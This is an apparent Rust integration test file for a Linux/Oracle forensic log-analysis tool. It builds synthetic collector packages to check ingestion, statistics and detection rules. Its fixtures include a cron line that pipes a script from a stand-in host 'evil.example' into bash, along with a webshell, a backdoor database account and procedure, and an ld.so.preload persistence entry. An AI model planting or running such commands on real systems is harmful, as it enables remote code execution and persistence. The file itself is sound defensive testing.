//! TLSC（tlsc/1，自研采集器）全链路集成测试：
//! 1) 合成 TLSC 包上传 → 入库 → 统计 → 进程链
//! 2) 真实 k8s-master result.linux（存在时运行）：旧格式直导 vs 转 TLSC 双栈等价性

use std::io::Read as _;

use serde_json::{json, Value};
use tracelens_lib::services::linux::{artifacts, db, query, upload};
use tracelens_lib::services::tlsc;

// ---------- 工具 ----------

fn temp_dir(tag: &str) -> tracelens_core::testutil::TempRoot {
    tracelens_core::testutil::TempRoot::new(&format!("tracelens-tlsc-{tag}"))
}

fn w(root: &std::path::Path, rel: &str, content: &str) {
    let p = root.join(rel);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, content).unwrap();
}

fn envelope_line(ts: Option<&str>, typ: &str, data: Value) -> String {
    serde_json::to_string(&json!({ "ts": ts, "type": typ, "data": data })).unwrap()
}

fn make_zip(staging: &std::path::Path) -> std::path::PathBuf {
    let zip_path = staging.parent().unwrap().join(format!("{}.tlsc.zip", staging.file_name().unwrap().to_string_lossy()));
    let f = std::fs::File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(f);
    let opts: zip::write::SimpleFileOptions = Default::default();
    for entry in walkdir::WalkDir::new(staging).into_iter().filter_map(|e| e.ok()).filter(|e| e.file_type().is_file()) {
        let rel = entry.path().strip_prefix(staging).unwrap().to_string_lossy().replace('\\', "/");
        zip.start_file(rel, opts).unwrap();
        std::io::copy(&mut std::fs::File::open(entry.path()).unwrap(), &mut zip).unwrap();
    }
    zip.finish().unwrap();
    zip_path
}

fn manifest_json(hostname: &str) -> String {
    serde_json::to_string_pretty(&json!({
        "spec": "tlsc/1",
        "tool": { "name": "tl-collector", "version": "0.1.0" },
        "host": { "hostname": hostname, "ip": ["10.0.0.5"], "os": "Ubuntu 22.04", "arch": "x86_64", "tz": "Asia/Shanghai" },
        "run": { "started": "2026-10-13T14:00:00.000Z", "finished": "2026-10-13T14:00:01.000Z",
                  "elevation": "root", "duration_ms": 1000, "args": {} },
        "collectors": [
            { "id": "ln_login", "status": "ok", "items": 3, "ms": 10 },
            { "id": "ln_files", "status": "degraded", "reason": "Web 扫描超限截断", "items": 2, "ms": 10 },
            { "id": "ln_process", "status": "ok", "items": 2, "ms": 10 }
        ],
        "files": []
    }))
    .unwrap()
}

// ---------- 1) 合成包端到端 ----------

#[test]
fn tlsc_zip_end_to_end() {
    let staging = temp_dir("syn");
    let mut login = String::new();
    login.push_str(&envelope_line(Some("2026-10-13T14:01:05.000Z"), "ln_login.ssh_failed", json!({
        "user": "admin", "src_ip": "185.1.2.3", "method": "password", "port": "40001",
        "file": "/var/log/auth.log", "line": "Failed password for invalid user admin from 185.1.2.3 port 40001 ssh2"
    })));
    login.push('\n');
    login.push_str(&envelope_line(Some("2026-10-13T14:05:00.000Z"), "ln_login.ssh_ok", json!({
        "user": "root", "src_ip": "10.0.0.8", "method": "publickey", "port": "51234",
        "file": "/var/log/auth.log", "line": "Accepted publickey for root from 10.0.0.8 port 51234 ssh2"
    })));
    login.push('\n');
    login.push_str(&envelope_line(None, "ln_login.wtmp_session", json!({
        "user": "shain", "src_ip": "192.168.1.9", "tty": "pts/1", "line": "Accepted login (wtmp) user=shain from=192.168.1.9"
    })));
    login.push('\n');
    w(&staging, "events/ln_login.jsonl", &login);

    let files = [
        envelope_line(None, "ln_files.webshell_scan", json!({ "path": "/var/www/html/sh.php", "size": 41, "suspect": true, "features": ["eval("], "line": "features=[eval(] size=41" })),
        envelope_line(None, "ln_files.webshell_scan", json!({ "path": "/var/www/html/index.php", "size": 22, "suspect": false, "line": "clean size=22" })),
        envelope_line(None, "ln_files.suid", json!({ "path": "/usr/bin/find", "line": "setuid bit" })),
    ].join("\n");
    w(&staging, "events/ln_files.jsonl", &files);

    let host = [
        envelope_line(None, "ln_host.hostname", json!({ "line": "web-01" })),
        envelope_line(None, "ln_host.listen", json!({ "proto": "tcp", "local": "0.0.0.0:22", "line": "tcp 0.0.0.0:22 pid=968 comm=sshd" })),
    ].join("\n");
    w(&staging, "events/ln_host.jsonl", &host);

    let cron = [
        envelope_line(None, "ln_cron.entry", json!({ "path": "/etc/crontab", "line": "*/5 * * * * root curl http://evil.example/x.sh|bash" })),
        envelope_line(None, "ln_cron.entry", json!({ "path": "/etc/cron.d/backup", "line": "0 2 * * * root /usr/local/bin/backup.sh" })),
    ].join("\n");
    w(&staging, "events/ln_cron.jsonl", &cron);

    let procs = [
        envelope_line(Some("2026-10-13T11:25:19.000Z"), "ln_process.proc", json!({ "pid": 1, "ppid": 0, "name": "systemd", "user": "root", "cmdline": "/sbin/init", "exe": "/sbin/init" })),
        envelope_line(Some("2026-10-13T11:25:20.000Z"), "ln_process.proc", json!({ "pid": 968, "ppid": 1, "name": "sshd", "user": "root", "cmdline": "sshd -D", "exe": "/usr/sbin/sshd" })),
        envelope_line(Some("2026-10-13T11:30:00.000Z"), "ln_process.proc", json!({ "pid": 4321, "ppid": 968, "name": "sshd", "user": "shain", "cmdline": "sshd: shain@pts/1", "exe": "/usr/sbin/sshd" })),
    ].join("\n");
    w(&staging, "events/ln_process.jsonl", &procs);

    w(&staging, "manifest.json", &manifest_json("web-01"));
    let zip_path = make_zip(&staging);

    let summary = upload::process_with(zip_path.to_str().unwrap(), |_, _, _| {}).expect("上传失败");
    assert_eq!(summary["format"], "tlsc");
    assert_eq!(summary["hostname"], "web-01");
    assert_eq!(summary["totalEvents"], 13);
    // manifest 摘要随批次落盘
    assert_eq!(summary["tlsc"]["elevation"], "root");
    assert_eq!(summary["tlsc"]["degraded"][0]["id"], "ln_files");
    // TLSC-01：批次时间范围只计有效时间——ts=null 的 wtmp / 文件 / 主机 / cron 行不得把起点拉成 0
    let earliest = tlsc::parse_ts_unix("2026-10-13T11:25:19.000Z").unwrap();
    let latest = tlsc::parse_ts_unix("2026-10-13T14:05:00.000Z").unwrap();
    assert_eq!(summary["timeRange"], json!([earliest, latest]), "元数据时间范围");

    let batch_dir = upload::linux_dir().join(summary["id"].as_str().unwrap());
    let conn = db::open_readonly(&batch_dir).unwrap();

    // 现有统计口径直接可用（零前端改动）
    let stats = query::stats(&conn).unwrap();
    let ssh: Vec<&Value> = stats["sshByIp"].as_array().unwrap().iter().collect();
    assert!(ssh.iter().any(|r| r["ip"] == "185.1.2.3" && r["fail"] == 1), "{ssh:?}");
    assert!(ssh.iter().any(|r| r["ip"] == "10.0.0.8" && r["ok"] == 1), "{ssh:?}");
    assert!(!stats["webshells"].as_array().unwrap().is_empty());
    assert!(!stats["listeners"].as_array().unwrap().is_empty());
    assert_eq!(stats["suspiciousCron"].as_array().unwrap().len(), 1);
    // 统计口径的批次时间范围与元数据一致
    assert_eq!(stats["timeRange"], json!([earliest, latest]), "统计时间范围");

    // 进程链（TLSC 分支）：3 节点、sshd→shain 会话子链、1 号为根
    let tree = artifacts::process_tree(&batch_dir).unwrap();
    assert_eq!(tree["total"], 3);
    assert_eq!(tree["roots"], 1);

    let _ = std::fs::remove_dir_all(&staging);
    let _ = std::fs::remove_file(&zip_path);
}

// ---------- 2) 真实数据双栈等价性 ----------

/// 旧 result.linux JSON → TLSC events 分片（仅转换统计口径相关类别）
fn write_legacy_as_tlsc(staging: &std::path::Path, result: &Value) {
    let mut login = Vec::new();
    let mut process = Vec::new();
    let mut files = Vec::new();
    let mut cron = Vec::new();
    let mut host = Vec::new();
    let empty = Vec::new();
    let arr = |k: &str| result.get(k).and_then(Value::as_array).unwrap_or(&empty);

    for it in arr("UserLoginInfo") {
        let get = |k: &str| it.get(k).and_then(Value::as_str).unwrap_or_default();
        let ok = get("content").contains("Accepted");
        login.push(envelope_line(
            Some(get("time")),
            if ok { "ln_login.ssh_ok" } else { "ln_login.ssh_failed" },
            json!({ "user": get("user"), "src_ip": get("path"), "method": get("type"), "line": get("content") }),
        ));
    }
    for it in arr("ProcessesInfo") {
        let get = |k: &str| it.get(k).and_then(Value::as_str).unwrap_or_default();
        process.push(envelope_line(
            Some(get("time")),
            "ln_process.proc",
            json!({
                "pid": get("pid").parse::<i64>().unwrap_or(0),
                "ppid": get("ppid").parse::<i64>().unwrap_or(0),
                "name": get("content").rsplit('/').next().unwrap_or(""),
                "exe": get("content"),
            }),
        ));
    }
    for it in arr("LinuxFilesinfo") {
        let get = |k: &str| it.get(k).and_then(Value::as_str).unwrap_or_default();
        files.push(envelope_line(
            Some(get("time")),
            "ln_files.webshell_scan",
            json!({ "path": get("path"), "suspect": get("type") == "Webshell", "line": get("content") }),
        ));
    }
    for it in arr("CronJobsInfo") {
        let get = |k: &str| it.get(k).and_then(Value::as_str).unwrap_or_default();
        cron.push(envelope_line(Some(get("time")), "ln_cron.entry", json!({ "path": get("path"), "line": get("content") })));
    }
    for it in arr("HostInfo") {
        let get = |k: &str| it.get(k).and_then(Value::as_str).unwrap_or_default();
        if get("type") == "Listen" {
            host.push(envelope_line(Some(get("time")), "ln_host.listen", json!({ "local": "", "line": get("content") })));
        }
    }
    for (module, lines) in [("ln_login", login), ("ln_process", process), ("ln_files", files), ("ln_cron", cron), ("ln_host", host)] {
        if !lines.is_empty() {
            w(staging, &format!("events/{module}.jsonl"), &lines.join("\n"));
        }
    }
}

#[test]
fn tlsc_real_data_equivalence() {
    let zip = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join(r"..\docs\MXAT离线化日志分析平台\日志采集\k8s-master_192.168.187.12.zip");
    if !zip.exists() {
        eprintln!("skip: k8s-master zip 不存在");
        return;
    }
    // 读取真实 result.linux
    let zf = std::fs::File::open(&zip).unwrap();
    let mut za = zip::ZipArchive::new(zf).unwrap();
    let mut raw = String::new();
    za.by_name("result.linux").unwrap().read_to_string(&mut raw).unwrap();
    let legacy: Value = serde_json::from_str(&raw).unwrap();

    // A) 旧格式直导
    let legacy_summary = upload::process_with(zip.to_str().unwrap(), |_, _, _| {}).unwrap();
    let legacy_dir = upload::linux_dir().join(legacy_summary["id"].as_str().unwrap());
    let legacy_stats = query::stats(&db::open_readonly(&legacy_dir).unwrap()).unwrap();
    let legacy_tree = artifacts::process_tree(&legacy_dir).unwrap();

    // B) 同数据转 TLSC 导入
    let staging = temp_dir("equiv");
    write_legacy_as_tlsc(&staging, &legacy);
    w(&staging, "manifest.json", &manifest_json("k8s-master"));
    let tlsc_zip = make_zip(&staging);
    let tlsc_summary = upload::process_with(tlsc_zip.to_str().unwrap(), |_, _, _| {}).unwrap();
    assert_eq!(tlsc_summary["format"], "tlsc");
    let tlsc_dir = upload::linux_dir().join(tlsc_summary["id"].as_str().unwrap());
    let tlsc_stats = query::stats(&db::open_readonly(&tlsc_dir).unwrap()).unwrap();
    let tlsc_tree = artifacts::process_tree(&tlsc_dir).unwrap();

    // 等价断言：SSH 排行 / Webshell / 可疑 cron / 监听 / 进程链总量
    let top = |s: &Value, k: &str| -> Value {
        let arr = s[k].as_array().unwrap();
        if k == "sshByIp" {
            json!(arr.iter().map(|r| json!({ "ip": r["ip"], "ok": r["ok"], "fail": r["fail"] })).collect::<Vec<_>>())
        } else {
            json!(arr.len())
        }
    };
    assert_eq!(top(&legacy_stats, "sshByIp"), top(&tlsc_stats, "sshByIp"), "SSH 排行双栈应一致");
    assert_eq!(top(&legacy_stats, "webshells"), top(&tlsc_stats, "webshells"));
    assert_eq!(top(&legacy_stats, "suspiciousCron"), top(&tlsc_stats, "suspiciousCron"));
    assert_eq!(top(&legacy_stats, "listeners"), top(&tlsc_stats, "listeners"));
    assert_eq!(legacy_tree["total"], tlsc_tree["total"], "进程链节点数双栈应一致");

    let _ = std::fs::remove_dir_all(&staging);
    let _ = std::fs::remove_file(&tlsc_zip);
}

// ---------- M17：ln_oracle 一包两库（TLSC Linux 包 → 自动派生 database 批次）----------

#[test]
fn tlsc_ln_oracle_derives_database_batch() {
    let staging = temp_dir("oracle");
    // 结构化库内取证分片（snapshots/ln_oracle.jsonl）
    let oracle_jsonl = format!(
        "{}\n{}\n{}\n",
        envelope_line(None, "ln_oracle.objects",
            json!({ "owner": "SCOTT", "name": "PWN", "object_type": "PROCEDURE",
                    "created": "2026-10-19 09:00:00", "last_ddl_time": "2026-10-19 09:05:00" })),
        envelope_line(None, "ln_oracle.source",
            json!({ "owner": "SCOTT", "name": "PWN", "object_type": "PROCEDURE",
                    "line": 12, "text": "Runtime.getRuntime().exec(cmd)" })),
        envelope_line(None, "ln_oracle.users",
            json!({ "username": "BACKDOOR", "account_status": "OPEN", "profile": "DEFAULT",
                    "created": "2026-10-19 08:00:00" })),
    );
    w(&staging, "snapshots/ln_oracle.jsonl", &oracle_jsonl);
    // 原件保全（raw/oracle/listener.log：一行成功 + 一行失败）
    w(&staging, "raw/oracle/listener.log", concat!(
        "19-OCT-2026 16:57:31 * (CONNECT_DATA=(SERVICE_NAME=orcl)(CID=(PROGRAM=python3)(HOST=atk)(USER=root))) * (ADDRESS=(PROTOCOL=tcp)(HOST=152.237.230.31)(PORT=44312)) * establish * orcl * 0\n",
        "19-OCT-2026 16:58:10 * (CONNECT_DATA=(SERVICE_NAME=CLDBExtension)) * (ADDRESS=(PROTOCOL=tcp)(HOST=152.237.230.31)(PORT=44320)) * establish * CLDBExtension * 12514\n",
    ));
    // 一个常规 events 分片保证 linux 批次本身非空
    w(&staging, "events/ln_host.jsonl",
        &format!("{}\n", envelope_line(None, "ln_host.hostname", json!({ "line": "db01" }))));
    w(&staging, "manifest.json", &manifest_json("db01"));
    let zip = make_zip(&staging);

    let summary = upload::process_with(zip.to_str().unwrap(), |_, _, _| {}).unwrap();
    assert_eq!(summary["format"], "tlsc");
    let db_batch = summary["dbBatch"].as_str().expect("应派生 database 批次").to_string();

    // 派生批次断言：listener 原件过 M16 工厂 + 结构化库内事件
    let ddir = tracelens_lib::services::database::upload::database_dir().join(&db_batch);
    let conn = tracelens_lib::services::database::db::open_readonly(&ddir).unwrap();
    let count = |sql: &str| -> i64 {
        conn.query_row(sql, [], |r| r.get(0)).unwrap()
    };
    assert_eq!(count("SELECT COUNT(*) FROM database_event WHERE source='oracle_listener'"), 2);
    assert_eq!(count("SELECT COUNT(*) FROM database_event WHERE kind='ddl_object'"), 1);
    assert_eq!(count("SELECT COUNT(*) FROM database_event WHERE kind='backdoor_source'"), 1);
    assert_eq!(count("SELECT COUNT(*) FROM database_event WHERE kind='account' AND user='BACKDOOR'"), 1);
    // 攻击 IP 首连与规则命中
    let s = tracelens_lib::services::database::query::stats(&conn).unwrap();
    assert!(s["topIps"].as_array().unwrap().iter().any(|x| x["value"] == "152.237.230.31"));
    let rules: Vec<String> = s["ruleHits"].as_array().unwrap().iter().map(|r| r["id"].as_str().unwrap().to_string()).collect();
    assert!(rules.contains(&"d-java-backdoor".to_string()), "库内源码应命中后门规则：{rules:?}");
    assert!(rules.contains(&"d-shell-program".to_string()), "python3 客户端应命中：{rules:?}");

    let _ = std::fs::remove_dir_all(&staging);
    let _ = std::fs::remove_file(&zip);
    let _ = std::fs::remove_dir_all(&ddir);
}

// ---------- L1：ln_persist → LnPersist 事件 + 可疑摘要 + 规则 ----------

#[test]
fn tlsc_ln_persist_events_and_rules() {
    tracelens_lib::services::trace::rules::ensure_db().unwrap();
    let staging = temp_dir("persist");
    w(&staging, "events/ln_host.jsonl",
        &format!("{}\n", envelope_line(None, "ln_host.hostname", json!({ "line": "db01" }))));
    let persist = format!("{}\n{}\n{}\n",
        envelope_line(None, "ln_persist.entry", json!({ "path": "etc/ld.so.preload", "content": "/tmp/evil.so", "bytes": 13, "suspicious": true })),
        envelope_line(None, "ln_persist.entry", json!({ "path": "etc/profile", "content": "export PATH=$PATH", "suspicious": false })),
        envelope_line(None, "ln_persist.entry", json!({ "path": "etc/shadow", "key": "empty_password", "value": "hacker", "suspicious": true })),
    );
    w(&staging, "events/ln_persist.jsonl", &persist);
    w(&staging, "manifest.json", &manifest_json("db01"));
    let zip = make_zip(&staging);

    let summary = upload::process_with(zip.to_str().unwrap(), |_, _, _| {}).unwrap();
    let dir = upload::linux_dir().join(summary["id"].as_str().unwrap());
    let conn = db::open_readonly(&dir).unwrap();
    let n: i64 = conn.query_row("SELECT COUNT(*) FROM linux_event WHERE source='LnPersist'", [], |r| r.get(0)).unwrap();
    assert_eq!(n, 3, "三行持久化快照应入库");
    let warn: i64 = conn.query_row("SELECT COUNT(*) FROM linux_event WHERE source='LnPersist' AND summary LIKE '⚠%'", [], |r| r.get(0)).unwrap();
    assert_eq!(warn, 2, "ld.so.preload 与空口令应带 ⚠ 摘要");
    // 统计 suspiciousPersist
    let s = query::stats(&conn).unwrap();
    let sp = s["suspiciousPersist"].as_array().unwrap();
    assert!(sp.iter().any(|x| x["value"] == "etc/ld.so.preload"), "{sp:?}");
    assert!(sp.iter().any(|x| x["value"] == "etc/shadow"));
    // 统一规则打标：LnPersist 行命中 L3 族
    let text = conn.query_row("SELECT summary || ' ' || content || ' ' || path FROM linux_event WHERE source='LnPersist' AND path='etc/ld.so.preload'", [], |r| r.get::<_, String>(0)).unwrap();
    let hits = tracelens_lib::services::detect_rules::tag_linux("LnPersist", &text);
    assert!(hits.iter().any(|r| r.id == "l-ldpreload"), "{:?}", hits.iter().map(|r| r.id).collect::<Vec<_>>());

    let _ = std::fs::remove_dir_all(&staging);
    let _ = std::fs::remove_file(&zip);
    let _ = std::fs::remove_dir_all(&dir);
}
